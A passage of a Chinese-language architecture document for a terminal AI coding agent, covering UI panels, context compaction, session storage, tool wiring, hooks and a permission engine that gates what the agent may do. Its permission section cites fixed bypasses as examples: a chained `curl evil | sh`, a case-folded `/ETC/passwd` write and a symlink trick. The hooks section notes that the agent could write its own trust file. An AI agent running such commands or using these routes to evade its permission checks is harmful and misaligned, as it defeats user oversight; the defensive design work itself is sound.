| `/help` `/exit` `/quit` | `printHelp()` / `shutdownAndQuit()` | — |

附件识别分支**必须排在所有命令之后**（否则 `/help docs/bug.png` 也会被识别成带图），
且在 `clearInput()` **之前**（否则 `attachmentsCancelled` 被复位、Ctrl+X 失效）。

### 面板抽象：两套，边界清楚

**本地选择器**（`/model`、思考设置、`/skill`、`/skills`、`/mcp`、`/hooks`、`/permissions`、`/tasks`）——纯 UI 态，
统一四件套：一个 `boolean picking*` 字段 + `render()` 里一行 `scope` + `onInputKey` 里一行前置分派
（键处理器**始终返回 HANDLED**，屏蔽全部文本编辑）+ `statusLine()` 里一行。
共享约定：`clampIndex` 夹下标、↑↓ 移动、`1-9` **只移高亮不隐式确认**、Esc 关闭、空列表直接 return
防除零。面板态状态行必须**自己回显 notice**（面板分支早于通用 notice 分支 return）。

差异点各有理由：`/permissions` 删除键是 `d` 且两段式确认（「删 deny 等于放宽权限，不该和顺手回车
共用一个键」）；`/tasks` 的 `k` 是终止键因而**刻意不提供 j/k 移动**；`/mcp` 启用走**后台 daemon
线程**（连接秒级，不能冻渲染循环）。

**模态请求**（审批 / 计划 / 问询）——背后各有一个阻塞的工具线程且它持着回合，完全不同的抽象：

- `sealed interface ModalRequest permits AskRequest, PermissionRequest, PlanRequest`，
  只有 `turnId()` 与 `cancel()`。sealed 要求同包，这就是 `PermissionRequest` 放在 `agent/`
  而非 `agent/permission/` 的原因。编译在 release=17，消费方一律 `instanceof` 链。
- `ConversationState` 持一条 `Deque<ModalRequest>`，容量 8。用队列而非单字段：`ParallelTasks`
  下多个子 agent 可能同时判出 ASK，单字段会让后来者覆盖前者、被覆盖那个线程**永久 park**。
- 三条入队回调都做迟到过滤且**每条路径必须应答**：问询迟到/队满 → `cancel()`；
  审批 → `DENY`（比 CANCEL 轻，回合继续）+ 队满时打一行可见 ERROR；计划迟到 → `CANCEL`、
  队满 → `KEEP_PLANNING`。
- UI 在每个 UI 批（`processUpdates`）里 `peekModal()`，用**引用比较**判队首身份变化。新增子类型必须在这里补分支，
  漏了不报错、后果是面板永不弹出、工具线程永久 park。
- 三条键处理器守同一纪律：**不得存在「既不应答也不取消」的出口**。退出统一
  **先 `removeModal(req)` 再应答**；CANCEL 交给共用的 `cancelTurnFor(req, notice)`。
- 计划正文**不进面板**（几十行会把输入框顶出屏幕），逐行 `printer.assistant` 下沉 scrollback，
  面板只放选项。

---

## 6. 上下文管理

### 6.1 `/context` 的数据来源

入口 `/context` → `ui.ContextUsage.report()` → `CodingAgent.contextStats()` → `ContextStats`。

- `sid` **快照一次**（两次读会被 `/clear` 换 volatile 撕裂）。
- 事件分桶：遍历 `getEvents(sid)` 按 `MessageType` 数 user/assistant/tool/other。
- token 分桶：`SessionTokenEstimator.estimateMessagesByType(...)`，**分桶与总数出自同一次遍历**，
  保证「总数 == 各分类之和」恒成立。单条口径 = text + `ToolResponseMessage` 各 responseData +
  assistant 各 tool_call 的 name+arguments。
- 视觉：按**激活 provider** 取 `VisionMaterializingChatModel.lastSnapshot()`——每家一个装饰器
  各记各的账，取错家会报陈旧但**看起来完全合理**的数字。
- `systemPromptTokens`：装配期一次性估算（把模板 param 填成与 `defaultSystem` 同源的文本再 estimate）。
- 缓存命中率：`usageAccumulator.snapshot()`，`promptTokens == 0` 返回 **null**（UI 整行不打印）。

`ContextUsage.report()` 另读两组工具数据，不写入 `ContextStats`，不改变状态栏或压缩阈值：

- **当前配置**：`CodingAgent.toolCosts()` 按常驻工具和按需加载工具池分组，后者始终列全部候选。`searchStatus()` 是主子任务共享的最近检索状态，不是上一主回合的记录。
- **上一主回合**：`toolContext` 携带独立的 `ToolTurn`。搜索和目标执行通过权限与 `PreToolUse` 后才计数；发现取原始搜索 JSON 返回名与候选池的交集，加载取实际交给主 `ChatModel` 的定义，目标调用失败也算尝试。搜索与执行分别计次，工具个数按注册名跨请求去重，未加载 = 池大小 − 已加载个数。`Summary.calls()` 是按首次调用顺序复制的只读快照，异常数只统计目标回调抛出的运行时异常；分词失败不隐藏计数。
- **请求口径**：按主模型逻辑请求计，不含 L1 重发。峰值取单次加载的候选定义估算量最大值；累计差额为逐请求求和的 `全池 − 当次加载 − 搜索入口`，可为负。只估名称、说明和 schema，不评估额外轮次和消息成本，不是账单。
- **发布**：正常结束、报错或取消时发布不可变的 `ToolTurn.Summary`，进行中仍读上一份。空池不沿用旧统计；切会话清空，迟到回调不能覆盖新值。统计不落盘，计量失败只提示不可用，不阻断执行。

**三笔账刻意分开**：`estimatedTokens` 只含会话存储文本；`visionTokens` 不含（图片从不进存储）；
`systemPromptTokens` 也不含（烘焙在 ChatClient）。合并会让「压缩阈值为什么没触发」无法解释。

渲染细节：「上下文占用」= `estimatedTokens + systemPromptTokens`（与状态栏百分比**同一分母**）；
构成百分比走 largest-remainder 分配、**合计恒 100%**；自动压缩行的分子刻意用 `estimatedTokens`
（不含系统提示词，与上方消息项之和对得上账）。

`refresh()` 由 `ContextUsageRefreshController` 按需触发（影响统计的事件标脏 + 500ms 防抖 + 单飞），
**必须在独立线程池跑**（大会话下估算耗时数百 ms）。

### 6.2 自动压缩与 `/compact`

**阈值**（`AgentTools`）：触发线 `max(32k, window × 0.70)`；自动目标预算
`max(8k, window × 0.55 − 16k)`；手动 `max(8k, window / 4 − 16k)`（16k 是给附件清单预留）。
三个预算都是 `LongSupplier`，`/model` 切换后下一次压缩立即跟随。

判定口径 `CompleteTokenCountTrigger`：`SessionTokenEstimator.estimateEvents(...) >= threshold`。

| 路径 | 触发 | 策略装饰 |
| --- | --- | --- |
| 自动 | `PreflightCompactionAdvisor`（`Flux.defer` 里，位置在 `SessionMemoryAdvisor` **之前**） | `Notifying( MediaReferencePreserving( Bounded ) )` —— Notifying 在最外层，报的是加清单后的净效果 |
| 手动 | `CodingAgent.compact()` → daemon 线程 → `sessionService.compact(sid, req -> true, manualStrategy)` | `MediaReferencePreserving( Bounded )`，**刻意不包 Notifying**（否则同一次失败上报两遍） |

手动路径自行发 started/finished 事件；`catch Error` 时先清状态再重抛（否则 UI 永卡「压缩中」、
`isBusy()` 恒真）。

`BoundedSummarizationCompactionStrategy` 的校准模式（生产走这条）：

- `CalibrationState` 按 `"provider:model"` 维护 `Interval(knownGood, goodProven, knownBad)`，
  进程内共享、**不持久化**、auto/manual 用**同一实例**（`/compact` 学到的容量立即被自动压缩复用）。
- 分支：已验证安全或中间区 → 乐观全量一次调用；失败先问 `SummarizerOverflow.isOverflow`
  （遍历 cause chain 匹配 8 个特征串）——**不是超限就落本地兜底，绝不拿网络错误调预算**。
- 是超限 → `parseWindowTokens` 按**锚定窗口值**的正则解析（Anthropic 那句里的数字是请求量，
  取错会钉在还会失败的水平）；无数字则减半探测（深度 ≤4）。
- `knownBad` 短路：**绝不重发注定失败的全量**。
- 三重安全阀（预算 <16k / 块数 >8 / 深度 >4）任一触发落 `localDigest` 纯本地摘要。

**回写形状**：策略返回官方六参 `CompactionResult(covered=被摘要替代, pinned=∅, preserved=kept,
summary=[UserMessage("[Earlier conversation summary]"), AssistantMessage(merged)])`，由
`DefaultSessionService.compact` 经 `FileSessionRepository.appendEvents(sid, events, expectedVersion)`
**CAS 追加**一个 `COMPACTION` 边界事件（payload 按 id 列 summary/preserved）+ 两条 synthetic 摘要事件——
压缩是 **append-only** 的：被覆盖事件原地留在日志里（`EventFilter.all()` 可读），活跃视图
（`EventFilter.active()` = `CompactionBoundary.project`）只是不再包含它们。`FileSessionRepository` 的
DTO 有 `eventType/payload` 分支专门落 boundary，重载无损；加载即净化 `SessionEvents.sanitize`
遇到 boundary 会跳过「折叠连续同角色」（折叠只留首条 id，会打断边界的 id 引用）。
被覆盖的原文由主 agent 的 `conversation_search` 工具召回（见 [8.1](#81-内置工具清单)）。
`replaceEvents`（`HistoryRewritingRepository`）仍保留给一组修复性改写（裁悬空 tool_calls / 删孤儿 /
外置文件内容 / 折尾部 user / 插话与 goal 标记的中段插入），它们都在**全日志**上做手术、不碰
user/assistant 文本，召回不受影响。设计稿：[2026-12-16 session-recall](../../docs/superpowers/specs/2026-12-16-code-tui-session-recall-design.md)。

`MediaReferencePreservingCompactionStrategy` 从 `coveredEvents`（**不是** `request.events()`，
否则清单随每次压缩膨胀）逐字捞 `<file_reference>`，渲成「会话附件清单」插到**最前**并打
`SYNTHETIC_KEY`（不打会成为「最后一条非合成 UserMessage」把视觉兑现锚点带偏）。保留最近 20 条，
超出**如实说明丢了多少**；计数原样透传，不编造。

---

## 7. 会话持久化与恢复

`FileSessionRepository`，目录 `<root>/.codetui/sessions/`，一 session 一 JSON。
按项目隔离靠 `root = user.dir`（记忆、artifacts、权限、MCP、模型偏好同级）。

- id 格式 `SessionIds.newId()` = UTC `uuuuMMdd'T'HHmmss` + `-` + UUID 前 6 位。
- 落盘范式照 `JdbcSessionRepository`：assistant 的 tool_calls 拆 `ToolCallDto`，
  tool 结果拆 `ToolResponseDto`。**原子写**（tmp + `ATOMIC_MOVE`，不支持则降级），
  IO 失败只 `log.warn`、**绝不写 stdout**（会撕 TUI）。
- 非 MESSAGE 事件（压缩 `COMPACTION` 边界：`eventType` + `payload`、无消息）有独立落盘分支，
  旧文件这两个字段为 null 即普通消息事件、零迁移。日志是 append-only 的：`appendEvent` /
  `appendEvents(CAS)` 只追加，压缩不删被覆盖事件，文件随会话只增不减（与官方 JDBC 仓库同理，靠 TTL）。
- **惰性加载**：构造函数不扫盘，各读写方法 `computeIfAbsent(sid, this::loadFromDisk)`。
  默认启动（新 id）根本不碰盘；坏文件 WARN 后视为不存在。
- **加载即净化**：`loadFromDisk` 末尾跑 `SessionEvents.sanitize`，三遍纯函数流水线，
  每遍无改动返回**同一引用**：
  1. `removeOrphanToolResults` —— 维护 open 集合，剔除无配对的 tool 结果；
  2. `collapseConsecutiveSameRole` —— 折叠相邻 user 与相邻**普通** assistant；
     `ToolResponseMessage` 与带 tool_calls 的 assistant **永不参与合并**。
     排在删孤儿之后，因为删掉夹在两 user 间的孤儿会新暴露连续 user；
  3. `trimToCleanPrefix` —— 裁尾部悬空 tool_calls。

`-c` 恢复链路：`hasContinueFlag` → `latestSessionId`（只扫文件名 + mtime，不解析全文）→
`sessionId` → `state.replayHistory(getMessages(sessionId))`（首次访问触发 load + sanitize）。

回放渲染 `ui.HistoryReplay.toReplayLines` 要**依次剥掉三种注入**：`InterjectionText.unwrap`
（包裹里那段是给模型的行为指引，不剥就成了「用户说过这句话」）、`stripSkillInstruction`、
`stripFileReferences`（渲成一行 `📎 name (w×h)`）——会话持久化的是「注入后」文本而实时 UI
显示的是原文。ASSISTANT 按 `\n` **逐行**拆（`printer.assistant` 只处理单行）；
tool_call 渲 `⏺ name 摘要` 且 `raw=null`（**不重绘 diff**，历史里的原文件可能早已改变）。

同一份历史另喂给 `HistoryReplay.lastTodoSnapshot`：找最后一次 `TodoWrite` 调用、反序列化其参数，
复用 `AgentTools.toLines` 格式化后重建 todo 面板——不用担心历史里混入子 agent 的 TodoWrite：
子 agent 的每次委派都是无会话记忆的一次性 `ChatClient` 调用（见 `SubagentRunner.execute`），
其内部工具调用从不写入主会话的持久化消息流，故这里扫到的一定是主 agent 自己的调用。

`onTurnStarted`（`ConversationState`）默认无条件清 todo 面板（新回合=新计划，用完即走，见上表步骤 d）；
`/continue`（`CodeTuiView`）派发前调 `state.preserveTodoOnNextTurn()`，让紧接着那次 `onTurnStarted`
跳过清空（一次性标记，消费后自动复位）——否则恢复/中断前还显示着的计划会在 `/continue` 一按下去就被清空，
直到模型自己因任务状态变化再调一次 TodoWrite 才重新出现，观感上像"主 agent 不再用 TodoWrite 了"。
只护 `todo`，不护 `subtasks`（任务面板）：谁在跑天然回合级，不管是不是 `/continue` 都该清。

`/clear` → `CodingAgent.clearContext()` 只换 volatile `sessionId`（下一回合自动建空会话），
**旧文件原样保留可 `-c` 恢复**；会话级清理与 `/resume` 的切换共用同一实现（6 个动作，见 7.1）。

所有跑在 reactive/后台线程的会话写入方法都**先把 `sessionId` 快照到局部变量**——防 UI 线程的
`/clear` 在两次读之间换掉 volatile，把旧会话的净化结果写进新会话 id。

### 7.1 会话管理（/resume 面板、/fork、--resume）

`SessionCatalog`（agent.session）是面板与 `--resume` 共用的轻量索引：`scan` 只读文件名 + mtime
（mtime 降序，瞬时）；首条用户消息摘要走 `firstUserDigest`——Jackson 流式逐 token 读 `events[]`、
读到首条 USER 即停（Jackson 3 坑：`JsonFactory` 在 `tools.jackson.core.json` 子包、字段名 token
是 `PROPERTY_NAME`、异常全 unchecked）。`/resume` 面板即本地选择器四件套（[5](#5-斜杠命令)）：
打开秒显列表（★ 当前会话 · id 前 15 位 UTC 解析成本地时间 · 无 digest 显「（无对话）」——
未补齐与确实无对话刻意同显示；可见行封顶 `SESSIONS_PICKER_CAP` 固定窗口、高亮移出才平移——
会话只增不减，全量渲染高度必超终端，Esc 收缩时 InlineDisplay 记账错位会吃掉输入框，同
`MODEL_PICKER_CAP` 的历史事故），
daemon 线程逐条**原位补**摘要——volatile 整体替换快照，`sessionEpoch` 代际计数守门：打开/
Esc/切换/删除各 `++`，daemon 每条回写前复核、过期即弃写（删除后旧快照回写会复活已删行/抹掉
digest，删除重启新代 daemon 重算）；Enter 恢复、
`f` 分叉选中项、`d` 两段式删除，**当前会话不可删**（删了下一回合 SessionMemoryAdvisor 会按 id
重建空文件），删除后重新 scan 复核、如实回报。恢复/分叉共用 `switchToSession`，对齐 `/clear`
完整模板：busy 复检（goal 自动轮与排队出队都能**无按键**自发启动回合，正是上一段 volatile 竞态）
→ 先验证存在再 `killAllBackgroundTasks` → `switchContext` → 复位 → 清屏（`scrollTail.clear` 防
resize 重放复活上个会话，`lastShownModel`/`pendingSkill` 一并复位）→ `replayHistory`（头行参数化
区分「已恢复 / 已分叉（源自 …，原会话保留）」）。`switchContext(String)` 与 `clearContext()`
同体——6 个切换动作（换 id、清用量/会话权限规则/插话/goal/todo 提醒）唯一实现，`/clear` 是 newId
特例；`switchContext` 首尾各多一步 goal 接线——开头 `GoalManager.reset()`、末尾 `restoreFrom(target)`
（目标会话带非终态快照 → `PAUSED(RESTORED)`；`/clear` 的新 id 无快照 → INACTIVE），顺序不可反，
见 [21](#21-目标循环goal)；UI 接线走 `SubmitHandler` 6 个 default 会话门面（currentSessionId / switchContext /
sessionExists / forkSession / deleteSession / sessionMessages）。`FileSessionRepository.fork`
复制源会话**已净化**事件并逐条重写事件 `sessionId`（直拷文件会让事件自报的 id 与所在文件对不上），
源会话不动、空会话拒绝。`--resume <id前缀>` 精确命中优先、其次唯一前缀，零/多命中列候选退出 1，
与 `-c` 互斥。三步剥离的单一出处是 `agent.session.UserTextStripper`（自 HistoryReplay 搬移，
后者委托）。

---

## 8. 工具体系

装配入口 `AgentTools.build`，产物 `AgentRuntime`（`client()` = `clients.get(activeProviderId)`）。

### Agent 预设与回合装配

[Agent 预设](guide/agent-presets.md) 是当前助手的工作配置，不是新建对话或委派子任务。读代码时从 `agent/preset/` 开始：

1. `PresetLoader` 解析 [内置定义](../src/main/resources/presets/) 和用户、项目目录中的 Markdown。`AgentPreset` 保存解析后的角色、环境、记忆、技能、委派和工具范围。自定义定义只继承一份内置定义，列表整体替换；允许列表缺省与显式空集合含义不同。
2. `PresetRegistry` 管理注册、用户选择和项目确认。`--preset` 只覆盖本次启动；项目确认还绑定路径、正文和继承后的有效配置。界面读取 `selectedForDisplay()`，派发前 `current()` 再检查已确认内容。不能用菜单里的高亮代替授权检查。
3. `CodingAgent.submit` 在手动挂载技能前调用 `capturePreset()`。`PresetTurn` 同时保留角色和本回合工具计划；`AgentTools.systemTemplate`、`PromptInputs.render` 按可用能力生成指引。`contextStats()` 估算当前系统提示时也用同源渲染，不用上次预设倒推。
4. 预设切换从下一回合生效。后台任务保留入队时的预设与工具上限，出队时再与最新清单求交；切换不能给旧任务追加能力，旧授权也不保证失效服务可以执行。

### 通用工具加载与搜索

`agent/discovery/ToolSettings` 读取用户级 `tools.json`。`ToolDispatch.resolve` 汇集已装饰的内置工具、搜索工具和 MCP 服务快照，`ToolPlanner.plan` 返回直接加载、按需候选、排除三个集合及原因。它接收加载偏好，不根据预设 ID 分支。

- 先排除禁用、隐藏、能力范围外和整工具拒绝项；带参数的规则仍在调用时判断。子任务白名单明确点名的获准工具直接提供。
- 其余工具依次看预设点名、预设来源、用户单工具、MCP 服务和系统默认值。`dev` 不覆盖工具配置，`minimal` 限定并常驻四个核心工具，`all` 覆盖加载偏好但不扩大权限。
- `toolSearchTool` 是否可见取决于选择、开关和权限，而非候选数量。已选且空池时直接返回 `[]`；有候选才挂发现 Advisor。未选时不注入搜索入口，也不将延迟工具提升为常驻。
- `/tools` 看 `ToolDispatch.describe` 输出的分组和原因；`/context` 看 `CodingAgent.toolCosts()` 的当前估算和 `ToolTurn` 记录的实际请求。验证用例见 `ToolSearchWireTest`、`PresetPolicyMatrixTest` 和 `ToolTurnTest`。详见[工具搜索指南](guide/tool-search.md)。

### 8.1 内置工具清单

| 注册名 | 来源 | 备注 |
| --- | --- | --- |
| `Read` `Write` `Edit` | `FileSystemTools` *(lib)* | |
| `Bash` `BashOutput` `KillShell` | `ShellTools` *(lib)* | |
| `Grep` `Glob` | `GrepTool` / `GlobTool` *(lib)* | 绑 workingDirectory=root |
| `WebFetch` | `SmartWebFetchTool` *(lib)* | 接 aux client；`maxContentLength=150k`、`maxRetries=3` |
| `AskUserQuestionTool` | *(lib)* | questionHandler = `UserQuestionBridge` |
| `TodoWrite` | `TodoWriteToolAdapter`（自写） | 把库工具入参从 `Todos` 摊平成 `List<TodoItem>`；description 经 `RenamedToolCallback` 原样移植 |
| `Memory*`（6 个） | `AutoMemoryTools` *(lib)* | **仅主 agent**，目录 `<root>/.codetui/memory` |
| `BraveWebSearch` | 库 `BraveWebSearchTool` | 库版注册名是 `WebSearch`，与博查撞名，经 `RenamedToolCallback` 改名 + 换中文描述 + 套 `TimeLimitedToolCallback(20s)`；仅配 `BRAVE_API_KEY` 才注册 |
| `BochaWebSearch` | `BochaWebSearchTool`（自写） | 仅配 `BOCHA_API_KEY` 才注册 |
| `ZhipuWebSearch` | `ZhipuWebSearchTool`（自写 REST） | 仅配 `ZHIPU_API_KEY`（与大模型共用一把）才注册；不引官方 SDK，离线 stub 单测全覆盖 |
| `DeepSeekWebSearch` | `DeepSeekWebSearchTool`（自写 REST） | 配 `DEEPSEEK_API_KEY`（与大模型共用一把）且 `DEEPSEEK_SEARCH_ENABLED≠0` 才注册；工具只留 `query` 一参（时间/域名过滤靠搜索语法写进搜索词），summary 渲染截断 800 字符；离线 stub 单测 + 真机冒烟全覆盖 |
| `Skill` | `ReloadableSkillTool` 代理 → `SkillToolFactory` 产物（库 `SkillsFunction`） | **始终注册**，零技能 / 全部禁用退化成空 delegate；禁用项不进描述、不可调用（`SkillEnablementStore`） |
| `Task` `ParallelTasks` | `ReloadableSubagentTool` 代理 → `SubagentTool` | `ParallelTasks` 仅主 agent；specs = 内置 4 + 六层目录自定义（见 [12](#12-子-agent)），`/reload` 热重载 |
| `TaskOutput` `ListTasks` | `background.BackgroundTaskTool` / `BackgroundTaskListTool` | 仅主 agent |
| `ExitPlanMode` | `PlanApprovalBridge.exitPlanModeTool` | 仅主 agent |
| `conversation_search` | 官方 `SessionRecallTools`（`spring-ai-session`） | 仅主 agent；按关键词搜**全日志**（含被压缩覆盖、已不在活跃视图的事件），`EventQuery` 只匹配消息 text、子串、忽略大小写（只保证 ASCII 字母），tool 结果和摘要事件（synthetic）本身搜不到；从 toolContext 读 `chat_memory_conversation_id`（`CodingAgent.submit` 放入，`SessionMemoryAdvisor` 不写 toolContext）；权限 INTERNAL；「什么时候该想起它」由系统提示词工作方式段的一条纪律提示（`AgentToolsSystemPromptTest` 钉住） |

组装形状：`rawTools` → `ToolCallbacks.from` → 追加 todo/skill/brave → 装饰循环 → `decorated[]` →
`toolsWithTask = decorated + memory + 6` → `AgentRuntime.builtinTools()`。这是可选目录，不是每次请求都会发送的工具表。
**尾部 6 个下标是硬编码相对偏移**，加工具漏改下标不会编译失败，只会让某个工具静默变 null
（`ToolRegistryCompletenessTest` 双向比对 + `AgentSessionRecallToolTest` 主/子 agent 工具集断言兜底）。

**主 agent 不把内置或 MCP 回调固定到 `defaultTools`**。`CodingAgent.submit` 使用回合快照，通过 `ToolDispatch.callbacks` 生成 `.tools(...)` 的参数。搜索入口在 `ToolDispatch.resolve` 加入目录，不在 `toolsWithTask` 数组内。
子 agent 经 `SubagentRunner.effectiveTools` 拼接。子 agent 拿到的 `decoratedList` **不含**
记忆工具与上表标「仅主 agent」的 6 个，因此不能递归 fan-out。

### 8.2 装饰链

```
PermissionCallback( ToolEventCallback( MediaExternalizingCallback( 真实工具 ) ) )
```

| 层 | 职责 | 为什么在这个位置 |
| --- | --- | --- |
| `PermissionCallback` | `engine.decide(name, input)`；ALLOW 转发 / DENY 返回拒绝串 / ASK 阻塞等 UI | 放内层会让被拒的调用先发 `onToolStarted`，TUI 显示成「运行中」再变失败；审批等待期状态栏还挂着「工具运行中」 |
| `ToolEventCallback` | 发 started/finished；**把 turnId/taskId 压入 ThreadLocal** | 它是 `currentTurnId()` 的唯一来源。外层的 `PermissionCallback` 必须从 `ToolContext` 取 turnId，读 ThreadLocal 会拿到 -1 或上次残值 |
| `MediaExternalizingCallback` | 工具返回的非文本内容当场落 artifact 引用，字节永不进模型 | 装在事件层内层，保住 CURRENT_TURN 与身份判断不变 |

`Task` / `ParallelTasks` / `TaskOutput` / `ListTasks` / `ExitPlanMode` / 记忆工具**只包两层**
（返回值是纯文本，无媒体可外置）；包 `PermissionCallback` 是为了「所有工具走同一条链」，
虽然它们类别都是 INTERNAL 恒放行。

### 8.3 生命周期钩子（hooks）

`agent.hooks` 6 类：`HookDefinition`、`HookEvent`（配置键 `PreToolUse`/`PostToolUse`/`Stop`/
`SessionStart`）、`HookSource`、`HookConfigLoader`、`HookRegistry`、`HookExecutor`。两层 hooks.json
（用户层 `~/.codetui/` + 项目层 `<root>/.codetui/`）**concat 合并**：同事件用户层在前、全部按序执行
（无名字可覆盖）；文件缺失/JSON 非法/缺 command/matcher 非正则 → WARN 跳过该文件或该条，绝不抛。

- **四事件语义**：Pre 在权限放行后同步跑，**exit 2 = 拦截**（stderr 截 2000 回给模型，UI 呈现
  started→fail；非 2 失败 WARN 放行）；Post 取 exit 0 且非空 stdout（截 2000）以
  `[PostToolUse 钩子输出]` 段追加进工具结果（在 `onToolFinished` **前**——UI 与模型都可见；失败
  不追加、经 `onHookNotice` 回执一行）；Stop 在 `handleComplete` 里**异步**提交（专用单线程 daemon
  executor，不阻塞 reactive 线程）；SessionStart 在 `assemble` 里同步跑（最坏 60s×N 拖首屏）。
  执行统一 `sh -c command`、cwd=root、stdin 喂 JSON payload、超时 `destroyForcibly`，**永不抛**。
- **超时**默认 60 钳 [1,120]（<1 回退默认，>120 截到 120）：上界刻意远小于流空闲默认 300s——钩子
  在工具线程同步静默，逼近空闲判定会自造「流重试→工具重跑→钩子再跑」循环。
- **信任模型**：项目层 hooks.json 的 sha256 记在 `~/.codetui/hooks-trust.json`（用户空间、按项目根
  绝对路径）；内容任何变更即失信任（下次启动 hash 失配 → 未信任，四事件全不跑）。`HookRegistry`
  是**活单实例**（build 第 8 参与 `wireHooks`→`bindHooks` 共享同一份），信任态 volatile——/hooks
  面板 `t` 原子写信任文件 + 就地翻转，对装饰链**即时生效**；文件 mtime 晚于信任时刻另有 ⚠ 复查提示。
- **挂载点**：Pre/Post 挂 `ToolEventCallback` 第 4 可选参（null=停用），`AgentTools` 内 **7 处构造点**
  （装饰循环/Task/ParallelTasks/TaskOutput/ListTasks/记忆/ExitPlanMode）全传；子 agent 与后台任务
  同样触发（payload 带 `taskId`/`turnId=-1` 供钩子自辨来源，引擎不筛来源）。
- **MCP 工具不挂钩**（非目标）：`McpRegistry.decorate` 维持 2 参构造（hooks=null），matcher 写
  `mcp__` 前缀永远等不到——黑名单场景对 MCP 价值低（权限层已对 UNKNOWN 兜底 ASK/DENY）。
- **残余风险**：hash 信任只防「信任后被改」，防不住 agent 自写信任文件（无沙箱既定立场，跨会话
  持久化执行向量，spec 已声明接受），见 `docs/superpowers/specs/2026-10-25-hooks-design.md`。

---

## 9. 权限层

### 9.1 判定顺序（`PermissionEngine.doDecide`）

`decide` 契约是**永不抛**：`catch RuntimeException` → `askOnly(...)`，失败关闭成 ASK
（不是 ALLOW 也不是 DENY）。

准备三件事：`ToolRegistry.lookup(toolName)` 取类别 → `ToolTargets.extract` 取判定目标
（路径目标必须 `normalize()`，不做等于 deny 规则形同虚设；只 normalize 不 `toRealPath`，
后者让「写尚不存在的文件」直接失败）→ COMMAND 类别才 `BashCommandSplitter.split`。

| # | 步骤 | 结论 | 跳过了什么 |
| --- | --- | --- | --- |
| 1 | deny 规则 | DENY | 跳过 2/4/5/6，全都更宽 → 安全 |
| ★ | BYPASS 直接放行 | ALLOW（仍跑一次底线检查，只作为「捎带的理由」留痕） | 核心不变量：**本档不产生任何 ASK** |
| 2 | 内置危险检查 `DangerousPaths` | `askOnly`，**刻意不给建议规则**（加任何 allow 都消不掉）。**PLAN 例外**：若 PLAN 本来就会拒则返回 DENY | 跳过 4（同为 ASK）/5/6 |
| 3 | *(预留插槽：工具自审)* | 本期无实现方，接口尚未定义（`PermissionEngine` / `PermissionBehavior` 注释里叫 `PermissionAware`） | — |
| 4 | ask 规则 | `askOnly` | 跳过 5、6 |
| 5 | allow 规则 | ALLOW | **唯一跳过了更严检查的地方**，靠下面两处不对称缓解 |
| 6 | 模式默认 `decideByMode` | 见 9.2 | PLAN 分支只放行只读与内部 |
| 7 | 兜底 | ASK + 建议 `工具名(*)` | — |

**两处刻意的不对称**（三个已实测的漏洞的支点）：

| 方向 | 命令分段 | 目标写法 |
| --- | --- | --- |
| deny / ask | 整串或**任一段**命中即命中 | 原写法 → `PathAliases` 解符号链接后写法 → 二者**小写形态**配「折叠孪生」规则，任一命中即命中 |
| allow | **必须每一段都命中**且 `parseable()`；例外是逐字相等的字面量规则 | **只认原写法配原规则一次匹配**（`foldedTwin` 对 ALLOW 返回 null） |

修的三个漏洞：`Bash(git status:*)` 曾放行 `git status; curl evil | sh`；
macOS APFS 大小写不敏感使 `deny Write(/etc/**)` 拦不住 `/ETC/passwd`；
`ln -s /etc x && Write x/passwd` 是两步符号链接绕过。

`separatorSensitive(entry)`：只有 COMMAND 与 UNKNOWN 保留 `hasShellSeparator` 守卫；
URL/query/bash_id 关掉——否则 `WebFetch(https://x/:*)` 会被 URL 查询串里的 `&` 打成「多段命令」。

### 9.2 四个权限模式

`PermissionMode.next()` 环：`DEFAULT → ACCEPT_EDITS → PLAN → BYPASS → DEFAULT`，**四档平权**，
BYPASS 也在 Shift+Tab 环上，不需要启动参数。

| 类别 | DEFAULT | ACCEPT_EDITS | PLAN | BYPASS |
| --- | --- | --- | --- | --- |
| INTERNAL / READ_ONLY | ALLOW | ALLOW | ALLOW | ALLOW |
| NETWORK_READ | ASK | ASK | ASK | ALLOW |
| FILE_WRITE | ASK | 工作区内 ALLOW，区外 ASK | **DENY** | ALLOW |
| COMMAND | 每段 `isReadOnly` 才 ALLOW | 额外放行「文件系统写 + 路径全在工作区内」的段 | 每段都只读才 ALLOW，否则 DENY | ALLOW |
| UNKNOWN（含全部 MCP） | ASK + 建议 `工具名(*)` | 同 | **DENY** | ALLOW |

几个必须记住的点：

- **PLAN 是 DENY 不是 ASK**——ASK 意味着用户能当场批准，那计划模式就名存实亡。拒绝串必须指路
  （当前档位 + 「改调 `ExitPlanMode`」+「不要重试本次操作」），否则模型把回合耗在重试上。
- **PLAN 下内置危险检查的特例**：不做的话 PLAN 下 `rm -rf ~` 是 ASK（可当场批准）而无害的
  `mvn test` 是 DENY，**结论倒置**。只读操作（读密钥）仍 `askOnly`——PLAN 承诺的是不动手，不是不读。
- **ACCEPT_EDITS 的命令段必须判工作区**：`isFileSystemWrite` 只看首词、完全不看目标在哪，
  不判则 `mkdir /etc/evil` 被放行**且理由写着「工作区内的文件操作」**。三条规则方向一律
  「拿不准就当区外」（`~` 开头判区外、通配符取字面前缀、其余按绝对/相对解析）。
- **BYPASS 的边界**：`deny` 规则仍生效（用户明令，且项目层文件是仓库带来的，clone 别人仓库时
  那些 deny 本来就是保护你的）；内置底线与 `ask` 规则一并舍弃——「一个名字带 dangerously 的开关，
  打开之后还在弹窗，那它就是在骗人」，且半无人值守时弹窗等于死锁（应答队列无超时）。

### 9.3 从判定到审批面板

`PermissionCallback.askThenAct`：

1. `ArrayBlockingQueue<PermissionOutcome>(1)` —— **每次调用新建，绝不复用**。实测共用的后果：
   `r1.cancel()` 的 CANCEL 被等在 `r2` 上的线程消费掉；迟到的 CANCEL 留在队列里被下一次调用读走，
   **杀掉用户刚刚批准的回合**。由此两条禁令：不得写重试循环读第二次、不得复用/重新武装 handoff。
2. `PermissionRequest` 紧凑构造器 `requireNonNull(responder)`——在构造期失败而不是排空期
   （队列 `[A,B]`，A 的 responder 为 null 会让 `cancelCurrent()` 排空循环抛 NPE 中断，
   **B 的工具线程永不被唤醒**）。
3. `asker.ask(...)` 抛异常 → **失败关闭成 DENY**（没送出去就没人应答，等下去必然永久 park）。
4. `handoff.take()` 无超时。`InterruptedException` → **重新置位中断标志**（take 清掉了它，
   不置位回去上层看不到取消）→ 抛 `PermissionCancelledException`。
5. 五种 `PermissionOutcome`：ALLOW_ONCE / ALLOW_SESSION / ALLOW_ALWAYS（后两者先 `remember`）/
   DENY / CANCEL。

**后台任务不弹面板**：判据只能是 `backgroundTaskId`（用 `taskId` 会让前台子 agent 的审批面板
静默消失），直接拒绝并按当前档位给三种不同理由（PLAN 下**刻意不提** `run_in_background=false`）。

